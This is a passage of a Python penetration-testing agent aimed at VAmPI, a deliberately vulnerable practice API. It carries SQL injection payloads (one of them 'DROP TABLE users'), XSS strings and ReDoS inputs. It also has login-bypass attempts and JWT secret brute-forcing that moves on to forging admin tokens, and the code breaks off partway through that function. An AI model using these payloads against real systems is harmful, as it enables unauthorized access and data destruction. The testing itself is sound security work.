"""
API Security Testing Agent for VAmPI Application
Performs comprehensive API penetration testing based on discovered endpoints
"""
import os
import sys
import json
import requests
import logging
import time
import jwt
import random
import string
from datetime import datetime
from typing import Dict, List, Any, Optional, Tuple
from urllib.parse import urljoin
import hashlib
import base64

# Add utils to path
sys.path.append(os.path.join(os.path.dirname(__file__), '..'))
from src.utils import generate_timestamp
from src.enhanced_security_report_generator import EnhancedSecurityReportGenerator

class APISecurityTestingAgent:
    """Comprehensive API Security Testing Agent for VAmPI Application"""
    
    def __init__(self, target_url: str = "http://localhost:5000", 
                 discovery_catalog_path: str = None):
        self.target_url = target_url.rstrip('/')
        self.session = requests.Session()
        self.session.timeout = 30
        self.logger = logging.getLogger(__name__)
        
        # Security testing configuration
        self.max_retries = 3
        self.request_delay = 0.1  # Rate limiting
        
        # Load discovered endpoints
        self.endpoints = []
        if discovery_catalog_path:
            self.load_discovery_catalog(discovery_catalog_path)
        
        # Authentication tokens and sessions
        self.auth_tokens = {}
        self.test_users = {}
        
        # Security test results
        self.security_results = {
            "executive_summary": {
                "overall_risk_rating": "Unknown",
                "total_vulnerabilities": 0,
                "critical_issues": 0,
                "business_impact": "Unknown",
                "compliance_status": "Unknown",
                "recommendation_priority": "Unknown",
                "estimated_fix_time": "Unknown"
            },
            "test_summary": {
                "total_tests": 0,
                "passed_tests": 0,
                "failed_tests": 0,
                "vulnerabilities_found": 0,
                "critical_vulnerabilities": 0,
                "high_vulnerabilities": 0,
                "medium_vulnerabilities": 0,
                "low_vulnerabilities": 0,
                "test_coverage": 0,
                "endpoints_tested": 0
            },
            "vulnerabilities": [],
            "remediation_roadmap": [],
            "technical_details": {
                "testing_methodology": "OWASP API Security Top 10",
                "tools_used": ["Custom Security Testing Agent", "JWT Analysis", "SQL Injection Scanner"],
                "test_duration": 0,
                "false_positive_rate": "Low"
            },
            "endpoint_results": {},
            "test_timestamp": None,
            "target_application": "VAmPI",
            "base_url": target_url
        }
        
        # Known VAmPI vulnerabilities to test for (specific to discovered endpoints)
        self.known_vulnerabilities = {
            "SQLI_001": "SQL Injection",
            "AUTH_001": "JWT authentication bypass via weak signing key", 
            "AUTH_002": "Unauthorized Password Change",
            "AUTHZ_001": "Broken Object Level Authorization",
            "DATA_001": "Mass Assignment",
            "DATA_002": "Excessive Data Exposure through debug endpoint",
            "ENUM_001": "User and Password Enumeration",
            "DOS_001": "RegexDOS (Denial of Service)",
            "RATE_001": "Lack of Resources & Rate Limiting"
        }
        
        # Common payloads for testing
        self.sql_payloads = [
            "' OR '1'='1", "' OR 1=1--", "'; DROP TABLE users--",
            "1' UNION SELECT NULL--", "admin'--", "' OR 'a'='a"
        ]
        
        self.nosql_payloads = [
            {"$ne": None}, {"$regex": ".*"}, {"$where": "1==1"},
            {"$gt": ""}, {"$exists": True}
        ]
        
        self.xss_payloads = [
            "<script>alert('XSS')</script>", 
            "javascript:alert('XSS')",
            "<img src=x onerror=alert('XSS')>"
        ]
        
        # Common JWT secrets for brute force
        self.jwt_secrets = [
            "secret", "key", "password", "123456", "admin", "test",
            "vampi", "default", "jwt_secret", "my_secret_key"
        ]

    def load_discovery_catalog(self, catalog_path: str):
        """Load endpoints from discovery catalog"""
        try:
            with open(catalog_path, 'r') as f:
                catalog = json.load(f)
                self.endpoints = catalog.get('endpoints', [])
                self.logger.info(f"Loaded {len(self.endpoints)} endpoints from discovery catalog")
        except Exception as e:
            self.logger.error(f"Failed to load discovery catalog: {e}")

    def run_comprehensive_security_tests(self) -> Dict[str, Any]:
        """Run comprehensive security testing on discovered endpoints for specific VAmPI vulnerabilities"""
        self.logger.info("Starting targeted VAmPI vulnerability testing...")
        self.security_results["test_timestamp"] = datetime.now().isoformat()
        
        # Test the 6 specific VAmPI vulnerabilities
        self.test_sql_injection()                    # SQLI_001 - API8:2019
        self.test_broken_object_level_authorization() # AUTHZ_001 - API1:2019  
        self.test_excessive_data_exposure()          # DATA_001 - API3:2019
        self.test_broken_user_authentication()       # AUTH_001/002 - API2:2019
        self.test_mass_assignment()                  # MASS_001 - API6:2019
        self.test_improper_assets_management()       # ASSETS_001 - API9:2019
        self.test_lack_of_rate_limiting()           # RATE_001 - Additional
        
        # Calculate final statistics
        self.calculate_test_statistics()
        
        self.logger.info("VAmPI vulnerability testing completed")
        return self.security_results

    def test_sql_injection(self):
        """Test for SQL injection vulnerabilities - specifically GET /users/v1/{user_id}"""
        self.logger.info("Testing SQL injection vulnerabilities...")
        
        # Test SQL injection on user endpoints that should be vulnerable
        vulnerable_endpoints = [
            ("/users/v1/1", "GET"),
            ("/users/v1/2", "GET"), 
            ("/users/v1/999", "GET"),  # Non-existent user
            ("/users/v1/'", "GET"),    # SQL injection payload
            ("/users/v1/1'", "GET"),   # SQL injection payload
        ]
        
        for endpoint_path, method in vulnerable_endpoints:
            response = self.make_request(method, endpoint_path)
            if response and self.detect_sql_injection_response(response, endpoint_path):
                self.add_vulnerability({
                    "id": "SQLI_001",
                    "title": "SQL Injection (API8:2019)",
                    "severity": "Critical",
                    "description": f"SQL injection vulnerability found in user endpoint. Database errors reveal internal structure.",
                    "endpoint": endpoint_path,
                    "method": method,
                    "payload": endpoint_path.split('/')[-1],
                    "parameter": "user_id",
                    "evidence": f"SQL error messages exposed in HTTP 500 response revealing database schema",
                    "impact": "Complete database compromise, data theft, data manipulation, privilege escalation",
                    "remediation": "Use parameterized queries, input validation, and proper error handling",
                    "attack_scenario": "Attacker manipulates user_id parameter to inject SQL code and extract database information",
                    "cvss_score": 8.1,
                    "api_security_category": "API8:2019 - Injection",
                    "exploitation_steps": [
                        "1. Access GET /users/v1/{user_id} with various user IDs",
                        "2. Observe detailed SQL error messages in HTTP 500 responses",
                        "3. Extract database schema information from error messages",
                        "4. Use SQL injection to extract sensitive data like passwords"
                    ]
                })
                break  # Only report once

    def test_broken_object_level_authorization(self):
        """Test Broken Object Level Authorization (API1:2019) - specifically GET /users/v1/{user_id}"""
        self.logger.info("Testing for BOLA/IDOR vulnerabilities...")
        
        # Test 1: Try accessing user endpoints without authentication
        for user_id in [1, 2, 3, 4, 5]:
            endpoint_path = f"/users/v1/{user_id}"
            
            response = self.make_request('GET', endpoint_path)
            
            if response and response.status_code == 200:
                try:
                    user_data = response.json()
                    if user_data and isinstance(user_data, dict):
                        self.add_vulnerability({
                            "id": "AUTHZ_001",
                            "title": "Broken Object Level Authorization (API1:2019)",
                            "severity": "High",
                            "description": f"User data accessible without authentication",
                            "endpoint": endpoint_path,
                            "method": "GET",
                            "evidence": f"User data retrieved without authentication: {user_data.get('username', 'user data')}",
                            "impact": "Unauthorized access to sensitive user data, privacy violations",
                            "remediation": "Implement proper authentication and object-level authorization checks",
                            "attack_scenario": "Unauthenticated user accesses sensitive user data by enumerating user IDs",
                            "cvss_score": 7.5,
                            "api_security_category": "API1:2019 - Broken Object Level Authorization",
                            "exploitation_steps": [
                                "1. Access GET /users/v1/{user_id} endpoint without authentication",
                                "2. Enumerate user IDs by incrementing values (1, 2, 3, etc.)",
                                "3. Extract sensitive information from users' profiles",
                                "4. No authentication required for access"
                            ]
                        })
                        return
                except:
                    pass

    def test_broken_user_authentication(self):
        """Test Broken User Authentication (API2:2019) - specifically POST /users/v1/login"""
        self.logger.info("Testing Broken User Authentication...")
        
        # Test 1: JWT token analysis for weak authentication
        test_token = self.create_test_user("authtest", "password123", "authtest@test.com")
        if test_token:
            try:
                # Analyze JWT token structure
                header = jwt.get_unverified_header(test_token)
                payload = jwt.decode(test_token, options={"verify_signature": False})
                
                # Check for weak JWT configurations
                weak_indicators = []
                
                # Check algorithm
                if header.get('alg') == 'none':
                    weak_indicators.append("No signature algorithm")
                
                # Check for weak secrets (try common ones)
                weak_secrets = ["secret", "key", "password", "123456", "vampi"]
                for secret in weak_secrets:
                    try:
                        jwt.decode(test_token, secret, algorithms=[header.get('alg', 'HS256')])
                        weak_indicators.append(f"Weak JWT secret: {secret}")
                        break
                    except:
                        continue
                
                # Check payload for sensitive info
                if 'password' in str(payload).lower():
                    weak_indicators.append("Password in JWT payload")
                
                if weak_indicators:
                    self.add_vulnerability({
                        "id": "AUTH_001",
                        "title": "Broken User Authentication (API2:2019)",
                        "severity": "High",
                        "description": f"JWT authentication implementation has weak security: {', '.join(weak_indicators)}",
                        "endpoint": "/users/v1/login",
                        "method": "POST",
                        "evidence": f"Weak authentication detected: {', '.join(weak_indicators)}",
                        "impact": "Authentication bypass, unauthorized access, token forgery",
                        "remediation": "Use strong JWT secrets, proper algorithms, secure token handling",
                        "attack_scenario": "Attacker exploits weak JWT implementation to bypass authentication",
                        "cvss_score": 7.0,
                        "api_security_category": "API2:2019 - Broken User Authentication",
                        "exploitation_steps": [
                            "1. Analyze JWT token structure and algorithm",
                            "2. Attempt to brute force JWT secret with common passwords",
                            "3. Create forged tokens with elevated privileges",
                            "4. Bypass authentication using forged tokens",
                            "5. Access protected resources without proper authentication"
                        ]
                    })
                    
            except Exception as e:
                self.logger.debug(f"JWT analysis failed: {e}")
        
        # Test 2: Authentication bypass attempts
        bypass_attempts = [
            {"username": "admin", "password": ""},
            {"username": "", "password": "admin"},
            {"username": "admin'--", "password": "anything"},
            {"username": "admin", "password": "admin"}
        ]
        
        for attempt in bypass_attempts:
            response = self.make_request('POST', '/users/v1/login', json=attempt,
                                       headers={'Content-Type': 'application/json'})
            
            if response and response.status_code == 200:
                try:
                    login_data = response.json()
                    if 'auth_token' in login_data or 'token' in login_data:
                        self.add_vulnerability({
                            "id": "AUTH_002",
                            "title": "Authentication Bypass (API2:2019)",
                            "severity": "Critical",
                            "description": f"Authentication can be bypassed with payload: {attempt}",
                            "endpoint": "/users/v1/login",
                            "method": "POST",
                            "evidence": f"Successful login with bypass payload: {attempt}",
                            "impact": "Complete authentication bypass, unauthorized system access",
                            "remediation": "Implement proper authentication validation and input sanitization",
                            "attack_scenario": "Attacker bypasses authentication using malformed or empty credentials",
                            "cvss_score": 9.1,
                            "api_security_category": "API2:2019 - Broken User Authentication"
                        })
                        break
                except:
                    pass

    def test_unauthorized_password_change(self):
        """Test unauthorized password change vulnerability"""
        self.logger.info("Testing unauthorized password change...")
        
        # Create two test users
        user1_token = self.create_test_user("user1", "password123", "user1@test.com")
        user2_token = self.create_test_user("user2", "password456", "user2@test.com")
        
        if not user1_token or not user2_token:
            self.logger.warning("Could not create test users for password change testing")
            return
        
        # Find password change endpoints
        password_endpoints = [ep for ep in self.endpoints if 'password' in ep['path']]
        
        for endpoint in password_endpoints:
            path = endpoint['path']
            
            # Try to change user2's password using user1's token
            test_path = path.replace('{user_id}', '2')  # Assume user2 has ID 2
            headers = {'Authorization': f'Bearer {user1_token}'}
            
            # Test unauthorized password change
            password_data = {
                "password": "newpassword123",
                "new_password": "hacked123"
            }
            
            response = self.make_request('PUT', test_path, json=password_data, headers=headers)
            
            if response and response.status_code in [200, 204]:
                self.add_vulnerability({
                    "id": "AUTH_002",
                    "title": "Unauthorized Password Change",
                    "severity": "High",
                    "description": "User can change another user's password without authorization",
                    "endpoint": test_path,
                    "method": "PUT",
                    "evidence": f"Successfully changed another user's password",
                    "impact": "Account takeover, unauthorized access to user accounts",
                    "remediation": "Implement proper authorization checks to ensure users can only change their own passwords",
                    "attack_scenario": "Attacker uses their valid token to change passwords of other users",
                    "exploitation_steps": [
                        "1. Register or compromise a valid user account",
                        "2. Identify password change endpoint pattern",
                        "3. Enumerate user IDs (1, 2, 3, etc.)",
                        "4. Use own authorization token to change other users' passwords",
                        "5. Login with newly set passwords to access victim accounts"
                    ]
                })

    def test_broken_object_level_authorization(self):
        """Test Broken Object Level Authorization (API1:2019) - specifically GET /users/v1/{user_id}"""
        self.logger.info("Testing Broken Object Level Authorization...")
        
        # Test 1: Try accessing user endpoints without authentication
        for user_id in [1, 2, 3, 4, 5]:
            endpoint_path = f"/users/v1/{user_id}"
            
            response = self.make_request('GET', endpoint_path)
            
            if response and response.status_code == 200:
                try:
                    user_data = response.json()
                    if user_data and isinstance(user_data, dict):
                        self.add_vulnerability({
                            "id": "AUTHZ_001",
                            "title": "Broken Object Level Authorization (API1:2019)",
                            "severity": "High",
                            "description": f"User data accessible without authentication",
                            "endpoint": endpoint_path,
                            "method": "GET",
                            "evidence": f"User data retrieved without authentication: {user_data.get('username', 'user data')}",
                            "impact": "Unauthorized access to sensitive user data, privacy violations",
                            "remediation": "Implement proper authentication and object-level authorization checks",
                            "attack_scenario": "Unauthenticated user accesses sensitive user data by enumerating user IDs",
                            "cvss_score": 7.5,
                            "api_security_category": "API1:2019 - Broken Object Level Authorization",
                            "exploitation_steps": [
                                "1. Access GET /users/v1/{user_id} endpoint without authentication",
                                "2. Enumerate user IDs by incrementing values (1, 2, 3, etc.)",
                                "3. Extract sensitive information from users' profiles",
                                "4. No authentication required for access"
                            ]
                        })
                        return
                except:
                    pass
        
        # Test 2: Try with created users if Test 1 didn't work
        user1_token = self.create_test_user("bola1", "password123", "bola1@test.com")
        if user1_token:
            for user_id in [1, 2, 3, 4, 5]:
                endpoint_path = f"/users/v1/{user_id}"
                headers = {'Authorization': f'Bearer {user1_token}'}
                
                response = self.make_request('GET', endpoint_path, headers=headers)
                
                if response and response.status_code == 200:
                    try:
                        user_data = response.json()
                        if user_data and 'username' in user_data:
                            username = user_data.get('username', '')
                            if username != 'bola1':  # We should only see our own data
                                self.add_vulnerability({
                                    "id": "AUTHZ_001",
                                    "title": "Broken Object Level Authorization (API1:2019)",
                                    "severity": "High",
                                    "description": f"User can access other users' data without proper authorization",
                                    "endpoint": endpoint_path,
                                    "method": "GET",
                                    "evidence": f"User1 successfully accessed User{user_id}'s data: {username}",
                                    "impact": "Unauthorized access to sensitive user data, privacy violations",
                                    "remediation": "Implement proper object-level authorization checks for all user-specific endpoints",
                                    "attack_scenario": "Authenticated user accesses data belonging to other users by changing user ID",
                                    "cvss_score": 7.5,
                                    "api_security_category": "API1:2019 - Broken Object Level Authorization",
                                    "exploitation_steps": [
                                        "1. Create or compromise a user account",
                                        "2. Login and obtain authentication token",
                                        "3. Access GET /users/v1/{user_id} endpoint",
                                        "4. Enumerate user IDs by incrementing/decrementing values",
                                        "5. Extract sensitive information from other users' profiles",
                                        "6. Potentially modify other users' data if PUT/DELETE are vulnerable"
                                    ]
                                })
                                return
                    except:
                        pass

    def test_mass_assignment(self):
        """Test Mass Assignment (API6:2019) - specifically POST /users/v1/register"""
        self.logger.info("Testing Mass Assignment vulnerability...")
        
        # Test the specific payload mentioned: {"username":"test","password":"test","admin":true}
        registration_data = {
            "username": "massassigntest",
            "password": "password123", 
            "email": "massassign@test.com",
            "admin": True,  # Try to assign admin role - specific payload from requirements
            "role": "admin",
            "is_admin": True,
            "permissions": ["admin", "read", "write", "delete"],
            "privilege": "admin"
        }
        
        response = self.make_request('POST', '/users/v1/register', 
                                   json=registration_data,
                                   headers={'Content-Type': 'application/json'})
        
        if response and response.status_code in [200, 201]:
            # Try to login with the created user
            login_response = self.make_request('POST', '/users/v1/login',
                                             json={"username": "massassigntest", "password": "password123"},
                                             headers={'Content-Type': 'application/json'})
            
            if login_response and login_response.status_code == 200:
                try:
                    login_data = login_response.json()
                    token = login_data.get('auth_token') or login_data.get('token')
                    
                    if token:
                        # Test if admin privileges were assigned by trying to access user list
                        headers = {'Authorization': f'Bearer {token}'}
                        admin_test = self.make_request('GET', '/users/v1', headers=headers)
                        
                        if admin_test and admin_test.status_code == 200:
                            try:
                                users_data = admin_test.json()
                                # If we can see multiple users or admin data, mass assignment worked
                                if isinstance(users_data, list) and len(users_data) > 1:
                                    self.add_vulnerability({
                                        "id": "MASS_001",
                                        "title": "Mass Assignment (API6:2019)", 
                                        "severity": "Medium",
                                        "description": "Application allows mass assignment of privileged fields during registration",
                                        "endpoint": "/users/v1/register",
                                        "method": "POST",
                                        "payload": '{"username":"test","password":"test","admin":true}',
                                        "evidence": f"Successfully registered user with admin privileges, can access {len(users_data)} users",
                                        "impact": "Privilege escalation, unauthorized administrative access",
                                        "remediation": "Implement field whitelisting and validate all input parameters",
                                        "attack_scenario": "Attacker includes additional privileged fields in registration request",
                                        "cvss_score": 6.0,
                                        "api_security_category": "API6:2019 - Mass Assignment",
                                        "exploitation_steps": [
                                            "1. Analyze normal registration request parameters",
                                            "2. Add additional fields like admin:true, role:admin, permissions, etc.",
                                            "3. Submit registration with extra privileged fields",
                                            "4. Login with created account",
                                            "5. Test if elevated privileges were assigned",
                                            "6. Access admin functions or sensitive data"
                                        ]
                                    })
                            except:
                                pass
                except:
                    pass

    def test_excessive_data_exposure(self):
        """Test Excessive Data Exposure (API3:2019) - specifically GET /users/v1"""
        self.logger.info("Testing Excessive Data Exposure...")
        
        # Test the users endpoint for SQL error that reveals password fields
        response = self.make_request('GET', '/users/v1')
        
        if response and response.status_code == 500:
            response_text = response.text.lower()
            
            # Check for password field exposure in SQL queries
            password_exposure_indicators = [
                'users.password',
                'password as users_password',
                'select users.id',
                'users.username',
                'users.email'
            ]
            
            found_indicators = [indicator for indicator in password_exposure_indicators if indicator in response_text]
            
            if found_indicators:
                self.add_vulnerability({
                    "id": "DATA_001",
                    "title": "Excessive Data Exposure (API3:2019)",
                    "severity": "Medium",
                    "description": f"Endpoint exposes sensitive database schema and password fields in error messages",
                    "endpoint": "/users/v1",
                    "method": "GET",
                    "evidence": f"SQL query reveals password field exposure: {', '.join(found_indicators)}",
                    "impact": "Information disclosure, database schema exposure, potential credential access",
                    "remediation": "Implement proper error handling and remove sensitive information from error messages",
                    "attack_scenario": "Attacker accesses user listing endpoint to discover database structure and sensitive fields",
                    "cvss_score": 6.5,
                    "api_security_category": "API3:2019 - Excessive Data Exposure",
                    "exploitation_steps": [
                        "1. Access GET /users/v1 endpoint without authentication",
                        "2. Analyze error response for database schema information",
                        "3. Identify password and other sensitive fields in SQL queries",
                        "4. Use discovered information for further attacks",
                        "5. Potentially extract actual data when database is accessible"
                    ]
                })
                return
        
        # If no SQL error, try testing with different approaches
        test_token = self.create_test_user("datatest", "password123", "datatest@test.com")
        if test_token:
            headers = {'Authorization': f'Bearer {test_token}'}
            response = self.make_request('GET', '/users/v1', headers=headers)
            
            if response and response.status_code == 200:
                try:
                    data = response.json()
                    content = response.text.lower()
                    
                    # Check for sensitive data exposure
                    sensitive_keywords = ['password', 'hash', 'salt', 'secret', 'token', 'key']
                    found_sensitive = [keyword for keyword in sensitive_keywords if keyword in content]
                    
                    # Check if multiple users' data is exposed
                    users_exposed = 0
                    if isinstance(data, list):
                        users_exposed = len(data)
                    elif isinstance(data, dict) and 'users' in data:
                        users_exposed = len(data.get('users', []))
                    
                    if found_sensitive or users_exposed > 1:
                        self.add_vulnerability({
                            "id": "DATA_001",
                            "title": "Excessive Data Exposure (API3:2019)",
                            "severity": "Medium",
                            "description": f"Endpoint exposes sensitive information or excessive user data",
                            "endpoint": "/users/v1",
                            "method": "GET",
                            "evidence": f"Sensitive keywords found: {', '.join(found_sensitive)}. Users exposed: {users_exposed}",
                            "impact": "Information disclosure, potential credential exposure, privacy violation",
                            "remediation": "Filter response data to only include necessary fields, implement field-level access control",
                            "attack_scenario": "Attacker accesses user listing endpoint to extract sensitive information",
                            "cvss_score": 6.5,
                            "api_security_category": "API3:2019 - Excessive Data Exposure",
                            "exploitation_steps": [
                                "1. Authenticate with any valid user account",
                                "2. Access GET /users/v1 endpoint",
                                "3. Analyze response for sensitive data fields",
                                "4. Extract password hashes, personal information, or system details",
                                "5. Use discovered information for further attacks"
                            ]
                        })
                        
                except Exception as e:
                    self.logger.debug(f"Data exposure test failed: {e}")

    def test_user_password_enumeration(self):
        """Test User and Password Enumeration"""
        self.logger.info("Testing User and Password Enumeration...")
        
        # Test username enumeration
        test_usernames = ["admin", "administrator", "test", "user", "guest", "vampi"]
        registration_responses = {}
        login_responses = {}
        
        # Test enumeration via registration
        for username in test_usernames:
            reg_data = {
                "username": username,
                "password": "testpass123",
                "email": f"{username}@test.com"
            }
            
            response = self.make_request('POST', '/users/v1/register', json=reg_data,
                                       headers={'Content-Type': 'application/json'})
            
            if response:
                registration_responses[username] = {
                    "status_code": response.status_code,
                    "response_time": response.elapsed.total_seconds(),
                    "response_length": len(response.text)
                }
        
        # Test enumeration via login  
        for username in test_usernames:
            login_data = {
                "username": username,
                "password": "wrongpassword"
            }
            
            response = self.make_request('POST', '/users/v1/login', json=login_data,
                                       headers={'Content-Type': 'application/json'})
            
            if response:
                login_responses[username] = {
                    "status_code": response.status_code,
                    "response_time": response.elapsed.total_seconds(),
                    "response_length": len(response.text),
                    "response_text": response.text
                }
        
        # Analyze responses for enumeration patterns
        unique_responses = set()
        for username, resp in login_responses.items():
            unique_responses.add((resp["status_code"], resp["response_length"]))
        
        if len(unique_responses) > 1:
            self.add_vulnerability({
                "id": "ENUM_001",
                "title": "User and Password Enumeration",
                "severity": "Medium",
                "description": "Application reveals information that allows username enumeration",
                "endpoint": "/users/v1/login",
                "method": "POST",
                "evidence": f"Different response patterns detected for various usernames",
                "impact": "Username enumeration leads to targeted attacks",
                "remediation": "Implement consistent error messages and response times for all authentication attempts",
                "attack_scenario": "Attacker enumerates valid usernames by analyzing application responses",
                "exploitation_steps": [
                    "1. Prepare list of common usernames",
                    "2. Submit login requests with common usernames and wrong passwords",
                    "3. Analyze response codes, messages, and timing differences",
                    "4. Identify valid usernames based on response patterns",
                    "5. Perform targeted brute force attacks on discovered usernames"
                ]
            })

    def test_regex_dos(self):
        """Test RegexDOS (Denial of Service)"""
        self.logger.info("Testing RegexDOS vulnerability...")
        
        # ReDoS payloads designed to cause exponential backtracking
        redos_payloads = [
            "a" * 50000,  # Long string
            "aaaaaaaaaaaaaaaaaaaaaaaaaaaaa!",  # Pattern that might cause backtracking
            "((((((((((a" * 100 + ")" * 100,  # Nested groups
            "a" * 1000 + "X",  # Long string with non-matching end
        ]
        
        # Test endpoints that might use regex validation
        test_endpoints = [ep for ep in self.endpoints if any(path in ep['path'] for path in ['/register', '/login', '/email'])]
        
        for endpoint in test_endpoints:
            path = endpoint['path']
            
            for payload in redos_payloads:
                test_data = {
                    "username": payload,
                    "email": f"{payload}@test.com",
                    "password": payload
                }
                
                start_time = time.time()
                response = self.make_request('POST', path, json=test_data,
                                           headers={'Content-Type': 'application/json'})
                end_time = time.time()
                
                response_time = end_time - start_time
                
                # If response takes unusually long (>5 seconds), it might be ReDoS
                if response_time > 5:
                    self.add_vulnerability({
                        "id": "DOS_001",
                        "title": "RegexDOS (Denial of Service)",
                        "severity": "Medium",
                        "description": f"Regular expression causes excessive processing time: {response_time:.2f} seconds",
                        "endpoint": path,
                        "method": "POST",
                        "payload": f"Long string payload ({len(payload)} characters)",
                        "evidence": f"Response time: {response_time:.2f} seconds",
                        "impact": "Application slowdown, potential denial of service",
                        "remediation": "Review and optimize regular expressions, implement input length limits",
                        "attack_scenario": "Attacker submits crafted input that causes regex engine to consume excessive CPU",
                        "exploitation_steps": [
                            "1. Identify input fields that use regular expression validation",
                            "2. Craft payloads designed to cause exponential backtracking",
                            "3. Submit payloads and measure response times",
                            "4. Scale attack with multiple concurrent requests",
                            "5. Cause service degradation or denial of service"
                        ]
                    })
                    break

    def test_improper_assets_management(self):
        """Test Improper Assets Management (API9:2019) - Compare security between API versions"""
        self.logger.info("Testing Improper Assets Management...")
        
        # Create test user for authentication
        test_token = self.create_test_user("versiontest", "password123", "version@test.com")
        if not test_token:
            self.logger.warning("Could not create test user for assets management testing")
            return
        
        # Test different API versions and endpoints
        version_endpoints = [
            "/users/v1",
            "/users/v2", 
            "/api/v1/users",
            "/api/v2/users",
            "/v1/users",
            "/v2/users"
        ]
        
        version_responses = {}
        headers = {'Authorization': f'Bearer {test_token}'}
        
        # Test each version endpoint
        for endpoint in version_endpoints:
            response = self.make_request('GET', endpoint, headers=headers)
            if response:
                version_responses[endpoint] = {
                    "status_code": response.status_code,
                    "headers": dict(response.headers),
                    "content_length": len(response.text),
                    "response_time": response.elapsed.total_seconds()
                }
        
        # Analyze differences between versions
        accessible_versions = []
        for endpoint, data in version_responses.items():
            if data["status_code"] == 200:
                accessible_versions.append(endpoint)
        
        # If multiple versions are accessible, check for security differences
        if len(accessible_versions) > 1:
            security_differences = []
            
            # Check for missing security headers in different versions
            for endpoint in accessible_versions:
                headers_present = version_responses[endpoint]["headers"]
                security_headers = ['X-Content-Type-Options', 'X-Frame-Options', 'X-XSS-Protection']
                missing_headers = [h for h in security_headers if h not in headers_present]
                
                if missing_headers:
                    security_differences.append(f"{endpoint}: missing {', '.join(missing_headers)}")
            
            # Check for different response structures or data exposure
            response_sizes = [version_responses[ep]["content_length"] for ep in accessible_versions]
            if max(response_sizes) - min(response_sizes) > 100:  # Significant difference in response size
                security_differences.append("Inconsistent data exposure across versions")
            
            if security_differences or len(accessible_versions) > 1:
                self.add_vulnerability({
                    "id": "ASSETS_001",
                    "title": "Improper Assets Management (API9:2019)",
                    "severity": "Medium",
                    "description": f"Multiple API versions accessible with inconsistent security controls",
                    "endpoint": ", ".join(accessible_versions),
                    "method": "GET",
                    "evidence": f"Accessible versions: {accessible_versions}. Security differences: {security_differences}",
                    "impact": "Inconsistent security controls, potential data exposure through legacy versions",
                    "remediation": "Deprecate old API versions, ensure consistent security controls across all versions",
                    "attack_scenario": "Attacker uses older API versions with weaker security controls to bypass protections",
                    "cvss_score": 5.0,
                    "api_security_category": "API9:2019 - Improper Assets Management",
                    "exploitation_steps": [
                        "1. Enumerate different API versions (v1, v2, etc.)",
                        "2. Test accessibility of each version with same credentials",
                        "3. Compare security controls between versions",
                        "4. Identify version with weakest security controls",
                        "5. Use vulnerable version to bypass security measures",
                        "6. Extract data or perform actions not allowed in newer versions"
                    ]
                })

    def test_lack_of_rate_limiting(self):
        """Test Lack of Rate Limiting"""
        self.logger.info("Testing Lack of Rate Limiting...")
        
        # Test rate limiting on login endpoint
        login_endpoint = None
        for endpoint in self.endpoints:
            if 'login' in endpoint['path'] and 'POST' in endpoint['methods']:
                login_endpoint = endpoint['path']
                break
        
        if not login_endpoint:
            self.logger.warning("No login endpoint found for rate limiting test")
            return
        
        # Perform rapid login attempts
        rapid_requests = 50
        success_count = 0
        start_time = time.time()
        
        for i in range(rapid_requests):
            login_data = {
                "username": f"testuser{i}",
                "password": "wrongpassword"
            }
            
            response = self.make_request('POST', login_endpoint, json=login_data,
                                       headers={'Content-Type': 'application/json'})
            
            if response and response.status_code not in [429, 503]:  # Not rate limited
                success_count += 1
        
        end_time = time.time()
        total_time = end_time - start_time
        requests_per_second = rapid_requests / total_time
        
        # If more than 80% of requests succeeded without rate limiting
        if success_count > (rapid_requests * 0.8):
            self.add_vulnerability({
                "id": "RATE_001",
                "title": "Lack of Rate Limiting",
                "severity": "Medium",
                "description": f"Endpoint allows {success_count}/{rapid_requests} requests without rate limiting",
                "endpoint": login_endpoint,
                "method": "POST",
                "evidence": f"Processed {requests_per_second:.2f} requests/second without throttling",
                "impact": "Brute force attacks, resource exhaustion, service abuse",
                "remediation": "Implement rate limiting and account lockout mechanisms",
                "attack_scenario": "Attacker performs brute force login attempts without being throttled",
                "exploitation_steps": [
                    "1. Identify authentication endpoints",
                    "2. Prepare common username/password combinations",
                    "3. Submit rapid authentication requests",
                    "4. Continue until successful login or service disruption",
                    "5. Use compromised accounts for further attacks"
                ]
            })

    def detect_sql_injection_response(self, response, payload):
        """Detect SQL injection based on response patterns"""
        if not response:
            return False
        
        response_text = response.text.lower()
        
        # SQL error indicators - more comprehensive list
        sql_errors = [
            'mysql_fetch_array',
            'ora-01756',
            'microsoft ole db provider',
            'unclosed quotation mark',
            'quoted string not properly terminated',
            'sql syntax',
            'mysql error',
            'postgresql error',
            'sqlite error',
            'syntax error',
            'unexpected token',
            'invalid query',
            'sqlite3.operationalerror',
            'mysql_num_rows',
            'ora-00933',
            'ora-00942',
            'pg_query',
            'warning: mysql',
            'valid mysql result',
            'mysqlclient',
            'postgresql query failed',
            'sqlite_exec',
            'sqlite_query',
            'sqlite_open',
            'near "',
            'sql command not properly ended',
            'ora-01756',
            'ora-00904',
            'ora-02020',
            'no such table',  # SQLite specific
            'sqlalchemy.exc.operationalerror',  # VAmPI specific
            'sql:',  # General SQL reference
            'traceback',  # Python traceback in response
            'sqlite3',  # SQLite references
            'database error',
            'db error'
        ]
        
        # Check for SQL error messages
        for error in sql_errors:
            if error in response_text:
                return True
        
        # Check for specific VAmPI SQL injection indicators
        if response.status_code == 500:  # Internal server error often indicates SQL error
            # Look for database-related error patterns
            if any(term in response_text for term in ['database', 'sql', 'query', 'table', 'sqlite', 'operationalerror']):
                return True
            
        # Check for boolean-based blind SQL injection patterns
        if "or '1'='1" in payload.lower() or "or 1=1" in payload.lower():
            # Look for different response behavior that might indicate successful injection
            if response.status_code == 200 and (
                'users' in response_text or 
                'user' in response_text or
                len(response_text) > 200  # Unusually long response might indicate data dump
            ):
                return True
        
        # Check for error-based injection - broader check
        if response.status_code in [400, 500] and any(
            error_term in response_text for error_term in ['error', 'exception', 'warning', 'failed', 'traceback']
        ):
            return True
        
        return False

    def test_jwt_secret_brute_force(self):
        """Test JWT secret brute force vulnerability"""
        self.logger.info("Testing JWT secret brute force...")
        
        # First, get a valid JWT token
        valid_token = self.get_valid_jwt_token()
        if not valid_token:
            self.logger.warning("No valid JWT token available for testing")
            return
        
        try:
            # Decode without verification to get header and payload
            header = jwt.get_unverified_header(valid_token)
            payload = jwt.decode(valid_token, options={"verify_signature": False})
            
            # Try common secrets
            for secret in self.jwt_secrets:
                try:
                    decoded = jwt.decode(valid_token, secret, algorithms=[header.get('alg', 'HS256')])
                    
                    # Create a malicious token with admin privileges
                    malicious_payload = payload.copy()
                    malicious_payload['role'] = 'admin'
                    malicious_payload['is_admin'] = True
                    
